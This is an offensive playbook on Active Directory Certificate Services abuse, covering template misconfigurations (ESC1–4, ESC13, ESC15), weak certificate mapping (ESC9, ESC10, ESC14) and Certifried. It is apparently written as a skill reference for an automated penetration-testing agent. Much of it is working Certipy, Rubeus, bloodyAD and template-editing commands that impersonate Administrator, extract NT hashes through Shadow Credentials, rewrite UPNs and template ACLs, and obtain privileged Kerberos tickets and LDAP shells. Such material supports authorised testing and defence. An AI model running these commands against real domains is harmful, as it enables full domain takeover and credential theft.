# ADCS — Certificate Template Misconfigurations & Weak Mapping

## Certificate Template Misconfigurations — Requester Controls Identity/Purpose

All need a CA-published, low-priv-enrollable template with a client-auth-capable EKU (Client
Authentication `1.3.6.1.5.5.7.3.2`, PKINIT Client Authentication `1.3.6.1.5.2.3.4`, Smart Card
Logon `1.3.6.1.4.1.311.20.2.2`, Any Purpose `2.5.29.37.0`, or no EKU).

### ESC1 — Template Allows SAN + Client Auth

Template has `ENROLLEE_SUPPLIES_SUBJECT` set (`msPKI-Certificate-Name-Flag`)
and a client-auth EKU: anyone who can enroll can name themselves anyone in
the SAN.

```bash
# LDAP filter to find it directly
Get-ADObject -LDAPFilter '(&(objectclass=pkicertificatetemplate)(!(mspki-enrollment-flag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-ra-signature=*)))(|(pkiextendedkeyusage=1.3.6.1.4.1.311.20.2.2)(pkiextendedkeyusage=1.3.6.1.5.5.7.3.2)(pkiextendedkeyusage=1.3.6.1.5.2.3.4))(mspki-certificate-name-flag:1.2.840.113556.1.4.804:=1))' -SearchBase 'CN=Configuration,DC=lab,DC=local'

# Request with an alternate identity: target UPN + target SID (strong mapping)
/opt/tools/Certipy/venv/bin/certipy req -u 'john@corp.local' -p 'Passw0rd!' -dc-ip "$DC_IP" -target 'ca.corp.local' \
  -ca 'corp-CA' -template 'ESC1' -upn 'administrator@corp.local' -sid "$ADMIN_SID"
Certify.exe request /ca:dc.domain.local\domain-DC-CA /template:VulnTemplate /altname:domadmin
```

Since KB5014754 the KDC checks the requester's SID against the
certificate's `szOID_NTDS_CA_SECURITY_EXT` extension (Full Enforcement is the
default from the February 2025 update and the only mode from the September 9,
2025 update) — an "Object SID mismatch" error means strong mapping is
enforced; `-sid <target-SID>` (above) puts the target's SID in the request
(`certipy account -u ... -dc-ip ... -user administrator read` shows it).
Certificates issued this way remain valid even after the impersonated
account's password is reset.
Enrollment rights held only by `Domain Computers` make the enrollee a machine
account, and rights held only by an Intune connector or NDES account hand the
subject to the certificate profile — `references/adcs-machine-enrollee.md`.

### ESC2 — Any Purpose / No EKU

Same as ESC1 but via `Any Purpose` EKU (`2.5.29.37.0`) or no EKU. If the requester can also
supply a SAN, exploit like ESC1; otherwise chain like ESC3 (use the cert's "any purpose" to
request a second certificate on someone else's behalf).

### ESC3 — Certificate Request Agent EKU

Template grants the **Certificate Request Agent** EKU (`1.3.6.1.4.1.311.20.2.1`): the holder
can request certificates *on behalf of other users*.

```bash
/opt/tools/Certipy/venv/bin/certipy req -u 'john@corp.local' -p 'Passw0rd!' -dc-ip "$DC_IP" -target 'ca.corp.local' -ca 'corp-CA' -template 'ESC3'
/opt/tools/Certipy/venv/bin/certipy req -u 'john@corp.local' -p 'Passw0rd!' -dc-ip "$DC_IP" -target 'ca.corp.local' -ca 'corp-CA' \
  -template 'User' -on-behalf-of 'corp\administrator' -pfx 'john.pfx'
```

### ESC4 — Template ACL Abuse

Attacker has dangerous write rights (`WriteProperty`/`WriteDacl`/
`WriteOwner`/`GenericWrite`/`GenericAll` — check for the "all properties"
right-GUID `00000000-0000-0000-0000-000000000000`) over a template object
that *isn't* otherwise vulnerable. Push the ESC1 misconfiguration onto it,
exploit, then restore.

```bash
# Certipy 5 — 1) back up the template and write the ESC1 shape; enroll rights go only to the SID you
#    pass (default S-1-5-11 = every authenticated user; a SID you do not control loses the restore).
#    -force skips the y/N prompt an exec/job (no TTY) cannot answer. record_cleanup it, citing the backup.
/opt/tools/Certipy/venv/bin/certipy template -u 'johnpc$@corp.local' -hashes :fc525c9683e8fe067095ba2ddc971889 -dc-ip "$DC_IP" \
  -template 'ESC4' -save-configuration 'ESC4.orig.json' -write-default-configuration "$JOHNPC_SID" -force
# 2) exploit as ESC1 with that same account (the CA can take minutes to load a changed template)
/opt/tools/Certipy/venv/bin/certipy req -u 'johnpc$@corp.local' -hashes :fc525c9683e8fe067095ba2ddc971889 -dc-ip "$DC_IP" \
  -target 'ca.corp.local' -ca 'corp-CA' -template 'ESC4' -upn 'administrator@corp.local' -sid "$ADMIN_SID"
# 3) restore the saved configuration (-no-save: do not back up the modified one over it)
/opt/tools/Certipy/venv/bin/certipy template -u 'johnpc$@corp.local' -hashes :fc525c9683e8fe067095ba2ddc971889 -dc-ip "$DC_IP" \
  -template 'ESC4' -write-configuration 'ESC4.orig.json' -no-save -force

# modifyCertTemplate — precise per-attribute edits (read ACL, then flip individual flags); not in the image: operator-provisioned
python3 modifyCertTemplate.py domain.local/user -k -no-pass -template user -dc-ip $DC_IP -get-acl
python3 modifyCertTemplate.py domain.local/user -k -no-pass -template user -dc-ip $DC_IP -add enrollee_supplies_subject -property mspki-Certificate-Name-Flag
python3 modifyCertTemplate.py domain.local/user -k -no-pass -template user -dc-ip $DC_IP -value 0 -property mspki-Certificate-Name-Flag   # restore
```

### ESC13 — Issuance Policy Linked to a Privileged Group

Template has an issuance policy (`msPKI-Certificate-Policy`) whose OID
object has an `msDS-OIDToGroupLink` pointing at a group that must be **empty**
and have **universal** scope (the default forest-wide groups are Enterprise
Admins, Schema Admins, Enterprise Key Admins and Enterprise RODCs; a custom
empty universal group is the usual target). Authenticating with a certificate
issued from that template puts the linked group's SID in the token as if you
were a member. The group's SID is only in the ticket obtained with that
certificate: go on with that TGT over Kerberos, never the password or hash.

Read the template's key algorithm first (`msPKI-RA-Application-Policies`,
`msPKI-Asymmetric-Algorithm`): one that demands `ECDSA_P256` refuses Certipy's
RSA request. Certipy and PKINITtools sign PKINIT with RSA only; Rubeus's PKINIT
instead signs the AuthPack through .NET `SignedCms` with the certificate's own
key. Test `asktgt /certificate:<thumbprint>` with an ECDSA certificate.

```bash
/opt/tools/Certipy/venv/bin/certipy find -u "$USER@$DOMAIN" -p "$PASS" -dc-ip $DC_IP -target dc.lab.local -oids -vulnerable -stdout   # -oids: issuance policies + linked groups
/opt/tools/Certipy/venv/bin/certipy req -u "$USER@$DOMAIN" -p "$PASS" -dc-ip $DC_IP -target "$CA_HOST" -ca <CA-NAME> -template <ESC13-Template>   # RSA-key template only
```
On an ECDSA template, enroll on a domain host as the enrolling user with a
`req.inf` whose `[NewRequest]` sets `KeyAlgorithm=ECDSA_P256`,
`ProviderName="Microsoft Software Key Storage Provider"`, `Exportable=TRUE`,
`MachineKeySet=FALSE` and whose `[RequestAttributes]` sets
`CertificateTemplate=<ESC13-Template>`. Run `certreq -user -new req.inf req.req` (without `-user`: "Machine context template conflicts with user context"), then `certreq -submit -config "<CA host>\<CA name>" req.req cert.cer` (without `-config` it prompts and an unattended command hangs), `certreq -user -accept cert.cer`, and export the PFX (`certutil -user -exportPFX -p '<pfx-pass>' My <thumbprint> esc13.pfx`). Import the PFX into the user store on the Windows host that runs Rubeus and request the TGT with its thumbprint:

```bash
Rubeus.exe asktgt /user:$USER /certificate:<thumbprint> /nowrap   # inherits the linked group's privileges
```
If LDAPS refuses the bind for channel binding, try LDAP on 389 with GSSAPI.
Next read what the linked group may write; for `gPLink` on an OU, go
to `skill_ref('ad-methodology', 'gpo-abuse')`.

### ESC15 — EKUwu / Arbitrary Application Policy (CVE-2024-49019)

Windows' proprietary **Application Policy** extension (same OID space as
EKUs) takes precedence over the EKU extension when both are present. A
**schema version 1** template with `ENROLLEE_SUPPLIES_SUBJECT=True` lets a
requester attach an arbitrary application policy — including Client
Authentication or Certificate Request Agent — to a template that was never
configured for either, turning any such template into an ESC1 or ESC3
primitive. Patched Nov 2024; check schema version and `ENROLLEE_SUPPLIES_
SUBJECT` on version-1 templates specifically.

```bash
# Turn a Server-Auth-only template (e.g. default WebServer) into a client-auth primitive
/opt/tools/Certipy/venv/bin/certipy req -u "$USER@$DOMAIN" -p "$PASS" -dc-ip $DC_IP -target "$CA_HOST" -ca CA \
  -template WebServer -upn "Administrator@$DOMAIN" -sid "$ADMIN_SID" -application-policies 'Client Authentication'
/opt/tools/Certipy/venv/bin/certipy auth -pfx administrator.pfx -dc-ip $DC_IP -ldap-shell   # interactive LDAP shell: run it in a session

# Or as an ESC3 primitive via the Certificate Request Agent application policy
/opt/tools/Certipy/venv/bin/certipy req -u "$USER@$DOMAIN" -p "$PASS" -dc-ip $DC_IP -target "$CA_HOST" -ca "$CA" \
  -template WebServer -application-policies '1.3.6.1.4.1.311.20.2.1'
/opt/tools/Certipy/venv/bin/certipy req -u "$USER@$DOMAIN" -p "$PASS" -dc-ip $DC_IP -target "$CA_HOST" -ca "$CA" \
  -template User -on-behalf-of "$DOMAIN\\Administrator" -pfx "$USER.pfx"
```

Detect candidates in the pod's BloodHound CE instance with `bloodhound_query`:
```cypher
MATCH p=(:Base)-[:MemberOf*0..]->()-[:Enroll|AllExtendedRights]->(ct:CertTemplate)-[:PublishedTo]->(:EnterpriseCA)-[:TrustedForNTAuth]->(:NTAuthStore)-[:NTAuthStoreFor]->(:Domain)
WHERE ct.enrolleesuppliessubject = True AND ct.authenticationenabled = False AND ct.requiresmanagerapproval = False AND ct.schemaversion = 1
RETURN p
```


## Weak Certificate Mapping & Identity Confusion

The template is unremarkable; the
DC's process for binding a presented certificate back to an AD account
(*certificate mapping*) is weak enough that a certificate legitimately
issued to a low-priv/attacker-controlled identity gets accepted as someone
else.

Mapping is **implicit** (SAN UPN/DNS vs `userPrincipalName`/`dNSHostName`/`sAMAccountName`) or
**explicit** (`altSecurityIdentities`); each can be weak or strong. Post-KB5014754 the KDC
prefers the `szOID_NTDS_CA_SECURITY_EXT` extension (requester's objectSid); the DC's
`StrongCertificateBindingEnforcement` key decides weak-mapping handling:

| DC has installed | Behaviour |
|---|---|
| May 10, 2022 update (before Apr 11, 2023) | Compatibility (`1`, default): weak mappings accepted with event 39; `0` disables the check |
| Apr 11, 2023 update | `0` is ignored and behaves as `1`; `2` = Full Enforcement |
| Feb 11, 2025 update | Full Enforcement unless the key is explicitly `1` |
| Sep 9, 2025 update or later | the key is no longer supported: Full Enforcement only — weak mappings (implicit UPN/DNS fallback, weak `altSecurityIdentities` types) are denied |

Every KDC-side weak-mapping path (ESC9, ESC10 case 1, ESC14 B–D, and ESC16 without ESC6 in `references/adcs-ca-acl.md`) works
only against a Compatibility-mode DC — no February 2025 update, or key `1` without the
September 9, 2025 update; a current DC denies the certificate whatever the template says. A SID
mismatch errors in every mode. Schannel uses `CertificateMappingMethods` instead (bitmask;
default changed from `0x1F` to `0x18`: `0x8`/`0x10` S4U2Self mappings are strong, `0x1`/`0x2`/`0x4`
subject/issuer/UPN are weak and off by default) — test this key whatever the DC's update level.

### ESC9 — No Security Extension

Template sets `CT_FLAG_NO_SECURITY_EXTENSION` in `msPKI-Enrollment-Flag`,
so the CA never embeds `szOID_NTDS_CA_SECURITY_EXT` — mapping falls back to
weak UPN-based matching, which needs a Compatibility-mode DC (table above);
against Full Enforcement only the
ESC6 + `-sid` SAN-URL variant works (see `references/adcs-ca-acl.md` § ESC16 — Security Extension Disabled on the CA). Requires `GenericWrite` (or
equivalent) over some account A to compromise a *different* account B.

```bash
# Attacker has GenericWrite on Jane, wants to compromise Administrator; read Jane's current UPN first (for the revert)
/opt/tools/Certipy/venv/bin/certipy account -u 'john@corp.local' -p 'Passw0rd' -dc-ip "$DC_IP" -user 'jane' read
/opt/tools/Certipy/venv/bin/certipy shadow -u 'john@corp.local' -p 'Passw0rd' -dc-ip "$DC_IP" -account 'jane' auto        # Jane's NT hash via Shadow Credentials
/opt/tools/Certipy/venv/bin/certipy account -u 'john@corp.local' -p 'Passw0rd' -dc-ip "$DC_IP" -user 'jane' -upn 'administrator' update   # target's sAMAccountName, no @suffix
/opt/tools/Certipy/venv/bin/certipy req -u 'jane@corp.local' -hashes "$JANE_NT_HASH" -dc-ip "$DC_IP" -target "$CA_HOST" -ca 'corp-DC-CA' -template 'ESC9'   # issued cert has no object SID
/opt/tools/Certipy/venv/bin/certipy account -u 'john@corp.local' -p 'Passw0rd' -dc-ip "$DC_IP" -user 'jane' -upn 'jane@corp.local' update   # revert to the value read above
/opt/tools/Certipy/venv/bin/certipy auth -pfx 'administrator.pfx' -dc-ip "$DC_IP" -username 'administrator' -domain 'corp.local'   # -domain required, cert has none
```

### ESC10 — Weak Certificate Mapping via Registry Keys

Two independent cases, same GenericWrite→UPN-rewrite→enroll→revert pattern
as ESC9 but triggered by a DC-side registry misconfiguration instead of a
template flag:

- **Case 1**: `StrongCertificateBindingEnforcement=0` (Disabled mode) — any
  client-auth template (even the default `User`) becomes exploitable via UPN
  spoofing, same steps as ESC9. The April 11, 2023 update ignores `0`, so this
  exists only on DCs missing that update; with the key at `1`, a certificate
  carrying the requester's SID extension fails the SID check — use an ESC9
  template or an ESC16 CA instead.
- **Case 2**: `CertificateMappingMethods=0x4` (UPN-only Schannel mapping) —
  set the victim's UPN to `computer$@domain` and authenticate over
  **Schannel** (`certipy auth ... -ldap-shell`), not Kerberos. Depends on an
  explicit downgrade from the `0x18` default, not on the KDC timeline.

```bash
/opt/tools/Certipy/venv/bin/certipy account -u "user@$DOMAIN" -p "$PASS" -dc-ip $DC_IP -user 'admin' read      # note the current UPN for the revert
/opt/tools/Certipy/venv/bin/certipy shadow -u "user@$DOMAIN" -p "$PASS" -dc-ip $DC_IP -account 'admin' auto
/opt/tools/Certipy/venv/bin/certipy account -u "user@$DOMAIN" -p "$PASS" -dc-ip $DC_IP -user 'admin' -upn 'computer$@'"$DOMAIN" update
/opt/tools/Certipy/venv/bin/certipy req -u "admin@$DOMAIN" -hashes "$NT_HASH" -dc-ip $DC_IP -target "$CA_HOST" -ca 'DOMAIN-CA' -template 'User'
/opt/tools/Certipy/venv/bin/certipy account -u "user@$DOMAIN" -p "$PASS" -dc-ip $DC_IP -user 'admin' -upn "$ADMIN_ORIGINAL_UPN" update    # revert
/opt/tools/Certipy/venv/bin/certipy auth -pfx 'computer.pfx' -dc-ip $DC_IP -ldap-shell    # Schannel, not PKINIT; interactive: run it in a session
```

There is no low-priv read of `StrongCertificateBindingEnforcement`/
`CertificateMappingMethods` — try blind.

### ESC14 — Weak Explicit Mapping (`altSecurityIdentities`)

Write access to a target's `altSecurityIdentities`, or a target with an existing *weak* explicit
mapping (`X509IssuerSubject`/`X509SubjectOnly`/`X509RFC822`) that a controlled account's
`cn`/`dNSHostName`/`mail` can be rewritten to match. Sub-scenarios: A — direct write to the
attribute; B — weak `X509RFC822`, rewrite the victim's `mail`; C — `X509IssuerSubject`, rewrite
the victim's `cn`; D — `X509SubjectOnly`, rewrite the victim's `dNSHostName`. One shape: make
the *victim's* identity attribute match the *target's* weak mapping, enroll as the victim,
authenticate as the target.

```bash
# A: direct write — enroll as target, then add a strong mapping to a controlled cert
/opt/tools/Certipy/venv/bin/certipy req -u "$VICTIM@$DOMAIN" -p "$VICTIM_PASS" -dc-ip $DC_IP -target "$CA_HOST" -ca $CA_NAME -template $TEMPLATE
/opt/tools/Certipy/venv/bin/certipy cert -pfx target.pfx -nokey -out target.crt
openssl x509 -in target.crt -noout -text     # pull Issuer + Serial Number
# craft "X509:<I>...<SR>..." and LDAP-modify the target's altSecurityIdentities to add it (ldap3 MODIFY_ADD), then:
/opt/tools/Certipy/venv/bin/certipy auth -pfx target.pfx -dc-ip $DC_IP
```

Detect write rights: `dacledit.py -action read -principal <you> -target <target> $DOMAIN/$USER:$PASS` (UNIX) or
`Get-WriteAltSecIDACEs` (Windows) / BloodHound. Detect existing weak mappings across the domain with `GetWeakExplicitMappings.py`
(not in the image: operator-provisioned). Scenario A writes a strong (`X509IssuerSerialNumber`) mapping, so it survives the
September 2025 cutoff; B–D ride weak explicit types and need a Compatibility-mode DC (table above).

### Certifried — CVE-2022-26923 (Machine Account Identity Confusion)

Same mapping-layer weakness pre-KB5014754 (not an ESC number): a domain user creating a computer
account gets validated write to its `dNSHostName`/`servicePrincipalName`. Clear the SPNs first
(so the DC's constraint check has nothing to conflict with), then set `dNSHostName` to the
*target's* hostname (e.g. the DC) — the `Machine` template cert is issued with that spoofed
`dNSHostName`.

```bash
bloodyAD -d lab.local -u user -p 'Pass123*' --host $DC_IP add computer cve 'CVEPassword1234*'   # needs MachineAccountQuota > 0
bloodyAD -d lab.local -u user -p 'Pass123*' --host $DC_IP set object 'CN=cve,CN=Computers,DC=lab,DC=local' dNSHostName -v DC.lab.local
/opt/tools/Certipy/venv/bin/certipy req -u 'cve$@lab.local' -p 'CVEPassword1234*' -dc-ip $DC_IP -target "$ADCS_IP" -ca 'lab-ADCS-CA' -template 'Machine'
/opt/tools/Certipy/venv/bin/certipy auth -pfx dc.pfx -dc-ip $DC_IP
```

A cert lacking `objectSid` after a `Machine`/`User` request means the patch isn't applied — both
KDC and CA must be patched to close it. `MachineAccountQuota` enum/abuse: `skill_ref('ad-methodology', 'recon-objects')`
§ MachineAccountQuota.
